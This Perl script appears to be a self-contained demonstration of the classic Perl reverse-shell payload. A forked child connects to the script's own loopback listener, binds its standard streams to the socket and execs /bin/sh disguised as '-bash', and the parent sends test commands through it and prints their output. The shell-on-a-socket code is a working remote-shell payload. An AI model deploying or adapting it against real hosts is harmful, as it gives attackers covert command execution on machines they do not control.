#!/usr/bin/perl
# The classic: a shell on a socket. The far end is in here too.
use Socket; use FileHandle;
socket(L, PF_INET, SOCK_STREAM, getprotobyname("tcp")); bind(L, sockaddr_in(0, inet_aton("127.0.0.1"))); listen(L, 1);
my ($port) = sockaddr_in(getsockname(L));
if (!($pid = fork)) {
  close(L);
  $system = '/bin/sh'; $ARGC = @ARGV;
  $target = "127.0.0.1";
  $proto = getprotobyname('tcp') || die("Unknown Protocol\n");
  socket(SERVER, PF_INET, SOCK_STREAM, $proto) || die("Socket Error\n");
  my $target = inet_aton($target);
  if (!connect(SERVER, pack "SnA4x8", 2, $port, $target)) { die("Unable to Connect\n") }
  if (!fork()) {
    open(STDIN, ">&SERVER"); open(STDOUT, ">&SERVER"); open(STDERR, ">&SERVER");
    exec {'/bin/sh'} '-bash' . "\0" x 4;
    exit(0);
  }
  wait; exit(0);
}
accept(C, L) or die; C->autoflush(1);
print C "echo in-\$((6*7))\n"; print scalar <C>;
print C "echo err >&2; exit 4\n"; print while <C>;
waitpid($pid, 0); print "end $?\n";
